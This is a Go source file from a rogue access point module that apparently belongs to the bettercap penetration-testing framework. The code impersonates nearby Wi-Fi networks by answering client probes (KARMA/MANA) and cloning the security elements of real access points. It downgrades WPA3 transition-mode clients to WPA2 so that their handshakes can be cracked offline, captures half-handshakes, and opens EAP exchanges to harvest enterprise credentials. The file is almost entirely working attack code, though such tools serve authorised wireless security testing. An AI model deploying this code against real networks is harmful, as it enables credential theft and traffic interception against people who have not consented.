package rogue

import (
	"bytes"
	"encoding/binary"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

// probeSSID extracts the requested SSID from a probe request frame ("" for
// broadcast probes). The information elements are parsed from the raw
// contents because gopacket does not decode them after a probe request.
func probeSSID(packet gopacket.Packet) (string, bool) {
	reqLayer := packet.Layer(layers.LayerTypeDot11MgmtProbeReq)
	if reqLayer == nil {
		return "", false
	}
	req, ok := reqLayer.(*layers.Dot11MgmtProbeReq)
	if !ok || len(req.Contents) < 2 {
		return "", false
	}
	// first IE is the SSID
	if req.Contents[0] != 0 || int(req.Contents[1]) > len(req.Contents)-2 {
		return "", false
	}
	return string(req.Contents[2 : 2+int(req.Contents[1])]), true
}

// learnSSID records the SSID in the client's preferred network list (and the
// global one) and returns when this client last probed for it (zero time
// when new). All tables are bounded, evicting the least recently seen
// entries: attacker-controlled MACs/SSIDs can not grow them indefinitely.
func (ap *RogueAP) learnSSID(client string, ssid string) time.Time {
	ap.mu.Lock()
	defer ap.mu.Unlock()

	if ap.pnl[client] == nil {
		if len(ap.pnl) >= maxTrackedClients {
			// evict the client whose most recent probe is the oldest
			oldest, oldestTime := "", time.Time{}
			for c, set := range ap.pnl {
				var last time.Time
				for _, t := range set {
					if t.After(last) {
						last = t
					}
				}
				if oldest == "" || last.Before(oldestTime) {
					oldest, oldestTime = c, last
				}
			}
			delete(ap.pnl, oldest)
		}
		ap.pnl[client] = make(map[string]time.Time)
	}

	now := time.Now()
	prev := ap.pnl[client][ssid]
	if _, known := ap.pnl[client][ssid]; !known && len(ap.pnl[client]) >= maxClientSSIDs {
		oldest := ""
		var oldestTime time.Time
		for s, t := range ap.pnl[client] {
			if oldest == "" || t.Before(oldestTime) {
				oldest, oldestTime = s, t
			}
		}
		delete(ap.pnl[client], oldest)
	}
	ap.pnl[client][ssid] = now
	ap.globalPnl[ssid] = now

	ap.evictGlobalLocked(now)
	return prev
}

// evictGlobalLocked bounds the global PNL, evicting the least recently seen
// entries together with their learned security posture. The base SSID's
// network is never evicted: it is the persona's reason to exist.
func (ap *RogueAP) evictGlobalLocked(now time.Time) {
	for len(ap.globalPnl) > maxTrackedSSIDs {
		oldest := ""
		var oldestTime time.Time
		for s, t := range ap.globalPnl {
			if s == ap.cfg.SSID {
				continue
			}
			if oldest == "" || t.Before(oldestTime) {
				oldest, oldestTime = s, t
			}
		}
		if oldest == "" {
			break
		}
		delete(ap.globalPnl, oldest)
		delete(ap.security, oldest)
		delete(ap.secIE, oldest)
		delete(ap.phyIE, oldest)
		delete(ap.realCaps, oldest)
	}
}

func (ap *RogueAP) pnlFor(client string) []string {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	out := make([]string, 0)
	for ssid := range ap.pnl[client] {
		out = append(out, ssid)
	}
	return out
}

func (ap *RogueAP) globalSSIDs() []string {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	out := make([]string, 0)
	for ssid := range ap.globalPnl {
		out = append(out, ssid)
	}
	return out
}

// rsnIECaps extracts the RSN capabilities field of a full RSN information
// element (id+length+body), reporting ok=false when unparseable.
func rsnIECaps(ie []byte) (uint16, bool) {
	if len(ie) < 2 || ie[0] != 0x30 || int(ie[1]) != len(ie)-2 {
		return 0, false
	}
	body := ie[2:]
	// version(2) + group cipher(4) + pairwise count(2) + N*4 + akm count(2) + M*4 + capabilities(2)
	off := 2 + 4
	if len(body) < off+2 {
		return 0, false
	}
	off += 2 + (int(binary.LittleEndian.Uint16(body[off:])) * 4)
	if len(body) < off+2 {
		return 0, false
	}
	off += 2 + (int(binary.LittleEndian.Uint16(body[off:])) * 4)
	if len(body) < off+2 {
		return 0, false
	}
	return binary.LittleEndian.Uint16(body[off:]), true
}

// rsnIEFor returns the RSN information element to advertise for the given
// SSID: the exact one cloned from the real network when known, the standard
// one for the configured mode (WPA2-PSK or WPA2-Enterprise), nil for open.
func (ap *RogueAP) rsnIEFor(ssid string) []byte {
	enc := ap.securityFor(ssid)
	if enc == EncryptionWPA2Enterprise {
		// WPA2-Enterprise RSN IE: CCMP with 802.1X AKM
		return []byte{
			0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
			0x00, 0x0f, 0xac, 0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x01, 0x00, 0x00,
		}
	}
	if enc == EncryptionOWE {
		return oweRSNIE()
	}
	if enc == EncryptionWPA3 || enc == EncryptionWPA3Only {
		if ie := ap.clonedIE(ssid); ie != nil {
			return ie
		}
		return saeRSNIE(enc)
	}
	if enc != EncryptionWPA2 {
		return nil
	}
	ap.mu.RLock()
	cloned := ap.secIE[ssid]
	ap.mu.RUnlock()
	if cloned != nil {
		return cloned
	}
	// standard WPA2-PSK/CCMP RSN IE (mirror of what a real AP would send)
	return []byte{
		0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
		0x00, 0x0f, 0xac, 0x04, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x02, 0x00, 0x00,
	}
}

// clonedIE returns the RSN information element cloned from the real network,
// when seen.
func (ap *RogueAP) clonedIE(ssid string) []byte {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	return ap.secIE[ssid]
}

func (ap *RogueAP) rsnIE() []byte {
	return ap.rsnIEFor(ap.cfg.SSID)
}

// allowedSSID returns true when the rogue should interact for the given
// SSID: the base SSID is always served, karma SSIDs go through the filter.
func (ap *RogueAP) allowedSSID(ssid string) bool {
	if ssid == ap.cfg.SSID {
		return true
	}
	if ap.cfg.OWETransition && ssid == ap.cfg.OWESSID {
		return true
	}
	return ap.cfg.Filter.allowSSID(ssid)
}

// sendProbeResponse transmits a probe response for the given SSID to the
// given client.
func (ap *RogueAP) sendProbeResponse(to net.HardwareAddr, ssid string) {
	if !ap.allowedSSID(ssid) {
		return
	}
	var extra []*layers.Dot11InformationElement
	if ap.cfg.OWETransition {
		if ssid == ap.cfg.SSID && ap.cfg.Encryption == EncryptionOpen {
			extra = append(extra, oweTransitionIE(ap.cfg.BSSID, ap.cfg.OWESSID))
		} else if ssid == ap.cfg.OWESSID {
			// the companion points back at the open BSS
			extra = append(extra, oweTransitionIE(ap.cfg.BSSID, ap.cfg.SSID))
		}
	}
	if ap.passpointFor(ssid) {
		// interworking / Hotspot 2.0 advertisement (Passpoint selection)
		extra = append(extra, ap.passpointIEs()...)
	}
	// cloned/synthesized PHY capabilities (scan-selection scoring)
	extra = append(extra, ap.extraIEsFor(ssid)...)
	if err := ap.sendBestEffort(packets.NewDot11ProbeResponse(ap.cfg.BSSID, to, ap.displaySSID(ssid), ap.Channel(), ap.rsnIEFor(ssid), ap.nextSeq(), extra...)); err != nil {
		ap.debug("could not send probe response: %v", err)
	}
}

// handleBeacon learns SSIDs and their security posture from nearby access
// points: they seed the impersonation pool (loud mode) and let us answer
// probes with the security their clients expect.
func (ap *RogueAP) handleBeacon(pkt gopacket.Packet, dot11 *layers.Dot11) {
	// ignore our own impersonation beacons, they would poison the learned
	// security postures
	if bytes.Equal(dot11.Address2, ap.cfg.BSSID) {
		return
	}
	ok, ssid := packets.Dot11ParseIDSSID(pkt)
	if !ok || ssid == "" || ssid == "<hidden>" {
		return
	}

	_, enc, _, _ := packets.Dot11ParseEncryption(pkt, dot11)
	learned := EncryptionOpen
	clone := true
	if enc == "WPA3" {
		if rsnHasPSKAKM(pkt) {
			// transition network (SAE+PSK AKMs): serve a plain WPA2 twin —
			// clients saved in transition mode match it and hand us an
			// offline-crackable WPA2 handshake (Dragonblood downgrade)
			learned = EncryptionWPA2
			clone = false
		} else {
			// WPA3-only: the SAE persona (online dictionary attack)
			learned = EncryptionWPA3Only
		}
	} else if enc != "" && enc != "OPEN" {
		// anything with a privacy posture is served our WPA2 persona
		learned = EncryptionWPA2
	}

	// clone the exact RSN information element when present
	for _, layer := range pkt.Layers() {
		if ie, ok := layer.(*layers.Dot11InformationElement); ok && ie.ID == layers.Dot11InformationElementIDRSNInfo {
			full := append([]byte{byte(ie.ID), ie.Length}, ie.Info...)
			// the real AP's capabilities (PMF etc.) decide which steering
			// primitive its clients honor — track them for the base SSID too
			if caps, ok := rsnIECaps(full); ok {
				ap.mu.Lock()
				ap.realCaps[ssid] = caps
				ap.mu.Unlock()
				ap.debug("beacon from %s for %q: rsn caps %04x", dot11.Address2, ssid, caps)
			}
			if clone {
				ap.LearnSecurityIE(ssid, full)
			}
			break
		}
	}

	ap.mu.RLock()
	_, knownPnl := ap.globalPnl[ssid]
	_, knownSec := ap.security[ssid]
	ap.mu.RUnlock()
	if !knownPnl || !knownSec {
		ap.debug("learned %s (%s) from beacons", ssid, enc)
	}
	ap.SeedSSID(ssid)
	ap.LearnSecurity(ssid, learned)
	ap.LearnBeaconIEs(ssid, pkt)
}

// rsnHasPSKAKM returns true when the RSN information element of a beacon
// lists the PSK AKM (00-0F-AC:2) alongside SAE — i.e. a WPA3 transition
// network.
func rsnHasPSKAKM(pkt gopacket.Packet) bool {
	for _, layer := range pkt.Layers() {
		ie, ok := layer.(*layers.Dot11InformationElement)
		if !ok || ie.ID != layers.Dot11InformationElementIDRSNInfo {
			continue
		}
		rsn, err := packets.Dot11InformationElementRSNInfoDecode(ie.Info)
		if err != nil {
			return false
		}
		for i := uint16(0); i < rsn.AuthKey.Count; i++ {
			if rsn.AuthKey.Suites[i].Type == 2 { // 00-0F-AC:2 = PSK
				return true
			}
		}
		return false
	}
	return false
}

func (ap *RogueAP) handleProbeRequest(packet gopacket.Packet, dot11 *layers.Dot11) {
	from := dot11.Address2
	// An armed bait is one-shot and fires on the target's next probe request,
	// before the normal responder logic (which may rate-limit or filter it).
	ap.handleBait(from)
	if !ap.cfg.Filter.allowMAC(from.String()) {
		return
	}
	ssid, ok := probeSSID(packet)
	if !ok {
		return
	}

	if ssid == "" {
		// broadcast probe: MANA behaviour - answer with what this client
		// wants (or everything we know in loud mode), plus our base SSID.
		// Hot (recently probed / boosted) SSIDs go first: a scanning client
		// dwells ~100ms, and late responses under TX load are never heard.
		if ap.cfg.SSID != "" {
			ap.sendProbeResponse(from, ap.cfg.SSID)
		}
		for _, s := range ap.hotList() {
			if s != ap.cfg.SSID {
				ap.sendProbeResponse(from, s)
			}
		}
		if ap.cfg.Karma {
			for _, s := range ap.pnlFor(from.String()) {
				if s != ap.cfg.SSID {
					ap.sendProbeResponse(from, s)
				}
			}
		}
		if ap.cfg.Loud {
			for _, s := range ap.globalSSIDs() {
				if s != ap.cfg.SSID {
					ap.sendProbeResponse(from, s)
				}
			}
		}
		return
	}

	// directed probe: always learn, answer if it's us or if karma is on
	prev := ap.learnSSID(from.String(), ssid)
	if !ap.allowedSSID(ssid) {
		return
	}
	companion := ap.cfg.OWETransition && ssid == ap.cfg.OWESSID
	if ssid == ap.cfg.SSID || ap.cfg.Karma || companion {
		// rate limit responses to the same client+ssid, chatty stations
		// would otherwise fill the TX queue; keep the window small: fast
		// scanners (iwlwifi) dwell on a channel for ~100ms only. The PNL
		// timestamp doubles as the last-probe marker.
		if time.Since(prev) <= 50*time.Millisecond {
			return
		}

		// beacon the probed SSID at full rate for a while: passive scanners
		// need to see it before they consider joining (the OWE companion
		// stays hidden by design)
		if !companion {
			ap.markHot(ssid)
		}

		ap.debug("answering probe from %s for %q", from, ssid)
		ap.sendProbeResponse(from, ssid)
	}
}

func (ap *RogueAP) handleAuthentication(packet gopacket.Packet, dot11 *layers.Dot11) {
	authLayer := packet.Layer(layers.LayerTypeDot11MgmtAuthentication)
	if authLayer == nil {
		return
	}
	auth, ok := authLayer.(*layers.Dot11MgmtAuthentication)
	if !ok {
		return
	}
	if auth.Algorithm == packets.Dot11AlgorithmSAE {
		// WPA3: commit/confirm exchange (harvest or full authenticator)
		ap.handleSAEAuth(packet, dot11)
		return
	}
	if auth.Algorithm != layers.Dot11AlgorithmOpen || auth.Sequence != 1 {
		ap.debug("ignoring auth from %s (algorithm=%d sequence=%d)", dot11.Address2, auth.Algorithm, auth.Sequence)
		return
	}
	from := dot11.Address2
	if !ap.cfg.Filter.allowMAC(from.String()) {
		return
	}
	ap.debug("authentication from %s", from)
	if err, raw := packets.NewDot11AuthResponse(ap.cfg.BSSID, from, layers.Dot11StatusSuccess, ap.nextSeq()); err != nil {
		ap.debug("could not build auth response: %v", err)
		return
	} else {
		ap.deliverToClient(from, raw)
	}

	ap.mu.Lock()
	cl := ap.clientLocked(from)
	cl.auth = true
	cl.asleep = false
	cl.queue = nil
	cl.lastAct = time.Now()
	ap.mu.Unlock()
}

func (ap *RogueAP) clientLocked(mac net.HardwareAddr) *clientState {
	key := mac.String()
	cl, found := ap.clients[key]
	if !found {
		if len(ap.clients) >= maxTrackedClients {
			ap.evictOldestClientLocked()
		}
		cl = &clientState{mac: mac}
		ap.clients[key] = cl
	}
	return cl
}

// evictOldestClientLocked drops the least recently active client, closing its
// EAP/PEAP state so the TLS goroutine exits. Caller must hold ap.mu.
func (ap *RogueAP) evictOldestClientLocked() {
	oldestKey := ""
	var oldest time.Time
	for key, cl := range ap.clients {
		if oldestKey == "" || cl.lastAct.Before(oldest) {
			oldestKey, oldest = key, cl.lastAct
		}
	}
	if cl, ok := ap.clients[oldestKey]; ok {
		if cl.eap != nil {
			cl.eap.close()
		}
		delete(ap.clients, oldestKey)
	}
}

// fingerprintClient derives a coarse client family from the information
// elements of its probe/association request: Apple devices carry the Apple
// vendor element, Passpoint-capable ones set the interworking extended
// capability, and the absence of HT support marks legacy/IoT stacks.
func fingerprintClient(pkt gopacket.Packet) string {
	apple := false
	passpoint := false
	ht := false
	for _, layer := range pkt.Layers() {
		ie, ok := layer.(*layers.Dot11InformationElement)
		if !ok {
			continue
		}
		switch ie.ID {
		case layers.Dot11InformationElementIDVendor:
			// gopacket keeps OUI + OUI type in OUI (4 bytes)
			if len(ie.OUI) >= 3 && ie.OUI[0] == 0x00 && ie.OUI[1] == 0x17 && ie.OUI[2] == 0xf2 {
				apple = true
			}
			if len(ie.OUI) >= 3 && ie.OUI[0] == 0x00 && ie.OUI[1] == 0x10 && ie.OUI[2] == 0xfa {
				apple = true
			}
		case layers.Dot11InformationElementIDExtCapability:
			if len(ie.Info) >= 4 && ie.Info[3]&0x80 != 0 { // bit 31: interworking
				passpoint = true
			}
		case layers.Dot11InformationElementIDHTCapabilities:
			ht = true
		}
	}
	switch {
	case apple:
		return "apple"
	case passpoint:
		return "passpoint-capable"
	case !ht:
		return "legacy/iot"
	}
	return "generic"
}

// clientRSNCaps returns the RSN capabilities the client advertised in its
// association request (zero when no RSN IE is present).
func clientRSNCaps(pkt gopacket.Packet) (uint16, bool) {
	for _, layer := range pkt.Layers() {
		ie, ok := layer.(*layers.Dot11InformationElement)
		if !ok || ie.ID != layers.Dot11InformationElementIDRSNInfo {
			continue
		}
		full := append([]byte{byte(ie.ID), ie.Length}, ie.Info...)
		return rsnIECaps(full)
	}
	return 0, false
}

// clientSelectedAKM returns the AKM suite type (00-0F-AC:x) the client
// selected in its (re)association request RSN IE — 2 for PSK, 6 for
// PSK-SHA256, 8 for SAE, 18 for OWE. ok=false when unparseable/absent.
func clientSelectedAKM(pkt gopacket.Packet) (uint8, bool) {
	for _, layer := range pkt.Layers() {
		ie, ok := layer.(*layers.Dot11InformationElement)
		if !ok || ie.ID != layers.Dot11InformationElementIDRSNInfo {
			continue
		}
		body := ie.Info
		// version(2) + group cipher(4) + pairwise count(2) + N*4
		if len(body) < 8 {
			return 0, false
		}
		off := 2 + 4
		off += 2 + int(binary.LittleEndian.Uint16(body[off:]))*4
		if len(body) < off+2 {
			return 0, false
		}
		// akm count(2) + first akm(4): in a (re)association request the
		// client advertises its single selection
		if n := int(binary.LittleEndian.Uint16(body[off:])); n < 1 {
			return 0, false
		}
		off += 2
		if len(body) < off+4 {
			return 0, false
		}
		akm := body[off : off+4]
		if akm[0] == 0x00 && akm[1] == 0x0f && akm[2] == 0xac {
			return akm[3], true
		}
		return 0, false
	}
	return 0, false
}

func (ap *RogueAP) handleAssociationRequest(packet gopacket.Packet, dot11 *layers.Dot11) {
	from := dot11.Address2
	ok, ssid := packets.Dot11ParseIDSSID(packet)
	if !ok {
		ap.debug("assoc from %s with unparseable SSID, dropped", from)
		return
	}
	// with ESSID stripping, impersonated SSIDs are advertised with a trailing
	// carriage return: map the association back to the real network
	ssid = ap.canonicalSSID(ssid)
	if !ap.cfg.Filter.allowMAC(from.String()) || !ap.allowedSSID(ssid) {
		ap.debug("assoc from %s for %q (filtered, dropped)", from, ssid)
		return
	}
	if ssid != ap.cfg.SSID && !ap.cfg.Karma {
		ap.debug("assoc from %s for %q (not us, dropped)", from, ssid)
		return
	}

	// per-SSID posture: karma SSIDs learned as WPA2 are served the WPA2 flow
	enc := ap.securityFor(ssid)

	// OWE completes the Diffie-Hellman inside the association exchange: our
	// public key goes into the response, so it must be computed up front
	var oweElement, owePMKBytes []byte
	if enc == EncryptionOWE {
		group, peerPub, ok := oweParseDH(packet)
		if !ok {
			ap.debug("assoc from %s for %q: OWE posture but no usable DH element, dropped", from, ssid)
			return
		}
		pmk, element, err := owePMK(group, peerPub)
		if err != nil {
			ap.debug("assoc from %s for %q: OWE exchange failed: %v", from, ssid, err)
			return
		}
		owePMKBytes, oweElement = pmk, element
	}

	// PMF is negotiated when both sides advertise the capability (bit 7 =
	// MFPC, 0x0080); computed before taking the lock: rsnIEFor takes the
	// read lock itself
	ourCaps, ourCapsOK := rsnIECaps(ap.rsnIEFor(ssid))
	cliCaps, cliCapsOK := clientRSNCaps(packet)
	pmf := ourCapsOK && cliCapsOK && ourCaps&0x0080 != 0 && cliCaps&0x0080 != 0
	akm, _ := clientSelectedAKM(packet)

	ap.mu.Lock()
	cl := ap.clientLocked(from)
	alreadyAssoc := cl.assoc && cl.ssid == ssid
	cl.aid = ap.nextAID
	ap.nextAID++
	cl.ssid = ssid
	cl.enc = enc
	cl.assoc = true
	cl.lastAct = time.Now()
	cl.assocAt = time.Now()
	cl.fp = fingerprintClient(packet)
	cl.pmf = pmf
	cl.akm = akm
	ap.mu.Unlock()

	ap.debug("association from %s for %q (aid 0x%x akm %d)", from, ssid, cl.aid, akm)

	buildResp := packets.NewDot11AssociationResponseExt
	if dot11.Type == layers.Dot11TypeMgmtReassociationReq {
		buildResp = packets.NewDot11ReassociationResponseExt
	}
	if err, raw := buildResp(ap.cfg.BSSID, from, cl.aid, enc != EncryptionOpen, oweElement, ap.nextSeq()); err != nil {
		ap.debug("could not build assoc response: %v", err)
		return
	} else {
		ap.deliverToClient(from, raw)
	}

	// Association requests can be retransmitted when the PHY ACK is lost;
	// only report a new association when the client is not already associated
	// to this SSID.
	if ap.cfg.OnAssociation != nil && !alreadyAssoc {
		ap.cfg.OnAssociation(from, ssid)
	}

	switch enc {
	case EncryptionWPA2:
		// the full authenticator when the password of this specific network
		// is known (configured for the base SSID or the pool credentials),
		// capture the half handshake otherwise
		if ap.passwordFor(ssid) != "" {
			ap.wpa2Start(cl)
		} else {
			ap.sendM1(cl)
		}
	case EncryptionWPA3, EncryptionWPA3Only:
		if cl.sae != nil && cl.sae.Valid() {
			// SAE completed: full authenticator with the derived PMK
			ap.saeStart4Way(cl)
		} else if enc == EncryptionWPA3 {
			// transition client that open-authenticated: the WPA2-PSK flow
			if ap.passwordFor(ssid) != "" {
				ap.wpa2Start(cl)
			} else {
				ap.sendM1(cl)
			}
		}
	case EncryptionOWE:
		// the DH exchange already produced the PMK: run the 4-way handshake
		ap.wpa2Start4Way(cl, owePMKBytes, suiteOWE)
	case EncryptionWPA2Enterprise:
		// start the EAP conversation to capture credentials
		ap.startEAP(cl)
	}
}

func (ap *RogueAP) handleTeardown(dot11 *layers.Dot11) {
	from := dot11.Address2
	ap.mu.Lock()
	if cl, found := ap.clients[from.String()]; found {
		cl.auth = false
		cl.assoc = false
		// the client is gone: terminate its EAP conversation
		if cl.eap != nil {
			cl.eap.close()
			cl.eap = nil
		}
	}
	ap.mu.Unlock()
}

func (ap *RogueAP) isAssociated(mac net.HardwareAddr) bool {
	ap.mu.RLock()
	defer ap.mu.RUnlock()
	cl, found := ap.clients[mac.String()]
	return found && cl.assoc
}

func (ap *RogueAP) handleData(packet gopacket.Packet, dot11 *layers.Dot11) {
	from := dot11.Address2
	if !ap.isAssociated(from) {
		ap.debug("data from %s but not associated, dropped (type %s)", from, dot11.Type)
		return
	}

	ap.mu.Lock()
	cl, found := ap.clients[from.String()]
	if found {
		cl.rxBytes += uint64(len(dot11.Payload))
		cl.lastAct = time.Now()
	}
	ap.mu.Unlock()
	if !found {
		return
	}
	// the posture this specific client associated with decides how its
	// traffic is processed: karma SSIDs can differ from the base network
	enc := cl.enc

	payload := dataPayload(dot11)

	// enterprise: EAPOL frames (unprotected) carry the EAP conversation
	if enc == EncryptionWPA2Enterprise {
		if len(payload) >= 8+4 &&
			payload[0] == 0xaa && payload[1] == 0xaa && payload[2] == 0x03 &&
			payload[6] == 0x88 && payload[7] == 0x8e && payload[9] == 0 { // LLC + eapol type EAP
			ap.handleEAP(from, payload[8+4:])
		}
		return
	}

	// EAPOL?
	if ok, key, _, _ := packets.Dot11ParseEAPOL(packet, dot11); ok {
		handshake := enc == EncryptionWPA2 || enc == EncryptionWPA3 || enc == EncryptionWPA3Only || enc == EncryptionOWE
		if handshake && key.KeyMIC && !key.KeyACK {
			if key.Secure {
				// M4 from the client: completes the 4-way handshake
				ap.wpa2HandleM4(from, packet, key)
			} else {
				// M2 from the client: capture the half-handshake (and
				// continue the full authenticator when a password is set)
				ap.handleM2(from, packet, key)
			}
		}
		return
	}

	if enc == EncryptionWPA2 || enc == EncryptionOWE {
		// only protected frames from clients with installed keys
		if !dot11.Flags.WEP() {
			ap.debug("data from %s dropped: unprotected but posture is %v", from, enc)
			return
		}
		plain, ok := ap.wpa2Decrypt(from, dot11)
		if !ok {
			return
		}
		ap.debug("decrypted %d B from %s", len(plain), from)
		payload = plain
	}

	if eth := llcToEthernet(dot11, payload); eth != nil {
		// steered clients ARP their previous gateway to validate the link:
		// answer for foreign addresses or they roam back before DHCP starts
		if reply := ap.arpAnswer(eth); reply != nil {
			ap.sendToClient(from, reply)
			return
		}
		if ap.dhcp != nil {
			if dhcp := dhcpFromEthernet(eth); dhcp != nil {
				ap.handleDHCP(from, dhcp)
				return
			}
		}
		if ap.cfg.OnClientData != nil {
			ap.cfg.OnClientData(from, eth)
		}
	} else if len(dot11.Payload) > 0 {
		// Null frames carry no payload by design (PS transitions)
		ap.debug("data from %s dropped: not LLC/SNAP (type %s, %d bytes)", from, dot11.Type, len(dot11.Payload))
	}
}

// handleDHCP answers a DHCP message from a client directly over the air.
func (ap *RogueAP) handleDHCP(client net.HardwareAddr, payload []byte) {
	msgType, _ := dhcpOptions(payload)
	reply, leased, err := ap.dhcp.Handle(payload, client)
	if err != nil {
		ap.debug("dhcp error for %s: %v", client, err)
		return
	}
	if reply == nil {
		return
	}
	ap.debug("dhcp type %d from %s, replying", msgType, client)

	replyType, _ := dhcpOptions(reply)

	dst := client
	dstIP := net.IP(net.IPv4bcast.To4())
	if replyType == dhcpNak {
		dst = network.BroadcastHw
	} else if len(payload) >= 28 && !net.IP(payload[12:16]).IsUnspecified() {
		// RENEWING/REBINDING client: unicast the ACK to its ciaddr.
		dstIP = net.IP(payload[12:16])
	} else if len(payload) >= 12 && binary.BigEndian.Uint16(payload[10:12])&0x8000 != 0 {
		// honor the BOOTP broadcast flag (0x8000 in the flags field)
		dst = network.BroadcastHw
	} else if len(reply) >= 20 {
		// new lease: unicast the reply to yiaddr and the client hardware address
		dstIP = net.IP(reply[16:20])
	}

	eth := buildDHCPReplyEthernet(ap.cfg.BSSID, dst, ap.dhcp.cfg.Gateway, dstIP, reply)
	ap.sendToClient(dst, eth)
	if leased != nil {
		ap.debug("dhcp lease %s -> %s", client, leased)
		if ap.cfg.OnLease != nil {
			ap.cfg.OnLease(client, leased)
		}
	}
}

// isQoSData returns true for the QoS data frame subtypes, which carry a 2
// bytes QoS control field after the 802.11 addresses.
func isQoSData(t layers.Dot11Type) bool {
	return t == layers.Dot11TypeDataQOSData || t == layers.Dot11TypeDataQOSDataCFAck ||
		t == layers.Dot11TypeDataQOSDataCFPoll || t == layers.Dot11TypeDataQOSDataCFAckPoll
}

// hasSNAPHeader reports whether the payload starts with an LLC/SNAP header
func hasSNAPHeader(payload []byte) bool {
	return len(payload) >= 8 && payload[0] == 0xaa && payload[1] == 0xaa && payload[2] == 0x03
}

// dataPayload positions a data frame payload at the LLC header. gopacket
// already parses the QoS control (and HT control) field into dot11.QOS /
// dot11.HTControl, so the payload normally starts at the LLC; only skip the
// 2 QoS bytes when a decoder left them in place.
func dataPayload(dot11 *layers.Dot11) []byte {
	payload := dot11.Payload
	if isQoSData(dot11.Type) && !hasSNAPHeader(payload) && len(payload) >= 2 {
		payload = payload[2:]
	}
	return payload
}

// llcToEthernet converts an LLC/SNAP prefixed data payload to an ethernet
// frame.
func llcToEthernet(dot11 *layers.Dot11, payload []byte) []byte {
	// LLC/SNAP header
	if !hasSNAPHeader(payload) {
		return nil
	}
	etherType := payload[6:8]
	body := payload[8:]

	eth := make([]byte, 0, len(body)+14)
	eth = append(eth, dot11.Address3...) // dst
	eth = append(eth, dot11.Address2...) // src
	eth = append(eth, etherType...)
	eth = append(eth, body...)
	return eth
}

// deliverToClient transmits a frame to a client, queueing it when the client
// is sleeping (it will be advertised in the TIM and delivered on PS-Poll or
// when it wakes up). Only associated clients can be queued for: TIM/PS-Poll
// delivery requires an AID, and a stale asleep flag from a previous
// association must never eat the auth/assoc responses of a reconnect.
// Frames are never queued in the first seconds after association: the client
// just transmitted (it is awake), and its PM bit only takes effect once the
// link is up — queueing its assoc response or first M1 deadlocks exactly the
// exchange that window is for (iOS retries the whole association after ~1 s).
func (ap *RogueAP) deliverToClient(client net.HardwareAddr, raw []byte) {
	ap.mu.RLock()
	cl, found := ap.clients[client.String()]
	asleep := found && cl.asleep && cl.assoc && time.Since(cl.assocAt) > 4*time.Second
	ap.mu.RUnlock()

	if asleep {
		ap.debug("queueing %d bytes for sleeping client %s", len(raw), client)
		ap.queueForClient(cl, raw)
		return
	}
	if err := ap.tx.Send(raw); err != nil {
		ap.debug("could not send data to %s: %v", client, err)
	} else if found {
		ap.mu.Lock()
		cl.txBytes += uint64(len(raw))
		cl.lastAct = time.Now()
		ap.mu.Unlock()
	}
}

// sendToClient wraps an ethernet frame into a FromDS data frame to the given
// associated client (or to the broadcast address).
func (ap *RogueAP) sendToClient(client net.HardwareAddr, eth []byte) {
	if len(eth) < 14 {
		return
	}
	broadcast := bytes.Equal(client, network.BroadcastHw)
	if !broadcast && !ap.isAssociated(client) {
		return
	}

	// the ethernet dst is the client; Address3 carries the source
	src := net.HardwareAddr(eth[6:12])
	etherType := uint16(eth[12])<<8 | uint16(eth[13])
	payload := eth[14:]

	if broadcast {
		// reach every associated class: one open frame when open clients are
		// present, one GTK-protected frame when WPA2 clients with installed
		// keys are; at most one of each
		open, protected := false, false
		ap.mu.RLock()
		for _, cl := range ap.clients {
			if !cl.assoc {
				continue
			}
			switch cl.enc {
			case EncryptionOpen:
				open = true
			case EncryptionWPA2, EncryptionOWE:
				if cl.w2 != nil && cl.w2.installed {
					protected = true
				}
			}
		}
		ap.mu.RUnlock()
		if !open && !protected {
			// nobody associated yet: follow the base persona
			open = ap.cfg.Encryption == EncryptionOpen
			protected = ap.gtk != nil
		}
		if protected {
			if err, raw := ap.wpa2EncryptToClient(client, src, etherType, payload); err == nil && raw != nil {
				ap.deliverToClient(client, raw)
			}
		}
		if open {
			if err, raw := packets.NewDot11DataFromDS(client, ap.cfg.BSSID, src, etherType, payload, ap.nextSeq()); err == nil {
				ap.deliverToClient(client, raw)
			}
		}
		return
	}

	ap.mu.RLock()
	cl, found := ap.clients[client.String()]
	enc := EncryptionOpen
	if found {
		enc = cl.enc
	}
	ap.mu.RUnlock()

	switch enc {
	case EncryptionWPA2, EncryptionOWE:
		// a data path exists only for clients of the full authenticator
		if !ap.wpa2KeysInstalled(client) {
			return
		}
		if err, raw := ap.wpa2EncryptToClient(client, src, etherType, payload); err == nil && raw != nil {
			ap.deliverToClient(client, raw)
		}
	case EncryptionWPA2Enterprise:
		// capture-and-drop: no data path
	default:
		if err, raw := packets.NewDot11DataFromDS(client, ap.cfg.BSSID, src, etherType, payload, ap.nextSeq()); err == nil {
			ap.deliverToClient(client, raw)
		}
	}
}
